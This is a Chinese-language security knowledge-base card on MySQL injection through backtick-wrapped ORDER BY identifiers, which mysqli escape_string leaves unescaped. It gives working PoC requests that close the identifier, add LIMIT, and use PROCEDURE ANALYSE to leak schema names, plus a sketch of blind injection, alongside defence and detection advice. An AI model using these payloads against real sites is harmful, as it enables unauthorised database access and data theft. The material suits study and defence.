---
id: web-generic-sqli-order-by-backtick-identifier-close-mysql-escape-string
title: ORDER BY 反引号包裹列名 + mysqli escape_string：mysql_real_escape_string 不转义反引号，order=winner` limit 1# 闭合注入
type: scenario
domain: web
path: web/generic/sqli
technique: order-by-backtick-identifier-close-mysql-escape-string
tags:
- sqli
- mysql
- order-by
- backtick
- identifier
- escape-bypass
- php
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1305
  verified_at: '2026-12-15T18:58:47+08:00'
  notes: 已对照原文与7张图核对：PHP ORDER BY 反引号包裹 + escape_string 模板、order0=winner 反引号 limit 1%23 闭合（页面从多行变 1 行）、date 反引号 limit 1 PROCEDURE analyse(1,1)%23 泄露 glotto.march.date/winner（img/05）、stripos 禁 benchmark 均与原文一致。正文个别反引号行内代码格式瑕疵不影响内容。原文未明确受影响版本，--clear 不设；无 sources 字段，无竞赛名称。未实测复现。
url: /docs/web/generic/sqli/web-generic-sqli-order-by-backtick-identifier-close-mysql-escape-string/
draft: false
kb_aliases:
- 反引号闭合注入
- ORDER BY 反引号注入
- escape_string 不转义反引号
- winner` limit 1#
- 列名反引号注入
---

## 一句话结论

PHP 代码把排序参数拼进反引号标识符：`$db->query("SELECT * FROM {$tables[$i]} " . ($order != '' ? "ORDER BY `".$db->escape_string($order)."`" : ""))`。`mysqli::escape_string`（mysql_real_escape_string）只转义 `\x00 \n \r \ ' " \x1a`，**不转义反引号**；传 `order0=winner\` limit 1%23` 即可用反引号闭合标识符，在 ORDER BY 之后注入 `LIMIT 1` 与 `#` 注释，页面从多行变一行即注入成立；后续可用 `PROCEDURE analyse` 报错读库表信息或 ORDER BY 表达式做盲注。

## 原理

- mysql_real_escape_string 的转义字符集是 NUL、`\n`、`\r`、`\`、`'`、`"`、Ctrl-Z——面向「引号包裹的字符串值」上下文；反引号（标识符引号）不在其内。
- 拼接模板为 `` ORDER BY `<escaped>` ``：标识符上下文用反引号包裹，攻击者可控值可含 `（反引号）与空格等，于是 `escape_string` 的输出原样进入 SQL 标识符位置。payload `winner` limit 1#` 闭合后形成：
  `SELECT * FROM march ORDER BY `winner` limit 1#``
  → 查询合法，只返回 1 行（原返回 8 行），页面回显变化即确认注入。
- 原文顺带用 `date` limit 1 PROCEDURE analyse(1,1)%23` 让 MySQL 的 PROCEDURE ANALYSE 在结果列名中带出 `glotto.march.date` / `glotto.march.winner`（库名/表名/列名），从而确认库表结构。
- 注入点因此成为 ORDER BY 后的 SQL 表达式位置，可继续做 `ORDER BY 表达式` 的布尔/侧信道盲注（sleep 与 benchmark 被 `stripos` 过滤时可用 RAND 种子等手法）。

## 触发条件

- PHP 应用把 GET/POST 参数以反引号包裹后拼进 `ORDER BY`（无列名白名单）。
- 使用 `mysql_real_escape_string` / `mysqli::escape_string` 等不转义反引号的转义函数。
- 输入中可传反引号与空格（GET 参数里 `%23` 为 `#` 注释，需 `%23` 编码）。

## 利用步骤

1. 猜测排序参数名（原文 `order0`~`order3`，对应 4 张表）。
2. 传 `order0=winner` limit 1%23`，观察结果行数/内容变化确认闭合成功。
3. 用 `order0=date` limit 1 PROCEDURE analyse(1,1)%23` 等读库表列信息（依据 MySQL 版本）。
4. 转为 ORDER BY 表达式盲注：`order0=winner` is not null, RAND(<布尔条件>)#` 等（见关联卡）。

## PoC

```text
GET /?order0=winner` limit 1%23
→ SELECT * FROM march ORDER BY `winner` limit 1#
→ 页面只显示 1 行

GET /?order0=date` limit 1 PROCEDURE analyse(1,1)%23
→ 结果列名泄露 glotto.march.date / glotto.march.winner
```

## 变体与关联

- 同族：转义函数与标识符上下文不匹配（esc_sql/sanitize 对 ORDER BY 无效）见 [[web-generic-sqli-order-by-escsql-identifier-context-mismatch]]；`desc` 反引号标识符注入见 [[web-generic-sqli-desc-backtick-identifier-union-injection]]。
- `PROCEDURE ANALYSE` 在 LIMIT 位置的用法见 [[web-generic-sqli-mysql-limit-procedure-analyse]]。
- ORDER BY 后的布尔侧信道见 [[web-generic-sqli-orderby-rand-seed-boolean-side-channel]]、[[web-generic-sqli-orderby-bitwise-or-expression-blind]]。

## 检测与防御

- 不要拼接标识符：列名/排序方向用白名单映射（如 `ASC/DESC` 与 `columns[]`）。
- 若必须动态排序，用 `preg_match('/^[A-Za-z0-9_]+$/')` 校验并去掉反引号/空格。
- 检测：请求参数含反引号、`%23`、`limit`、`procedure`、`rand(` 等关键字与 ORDER BY 参数名。
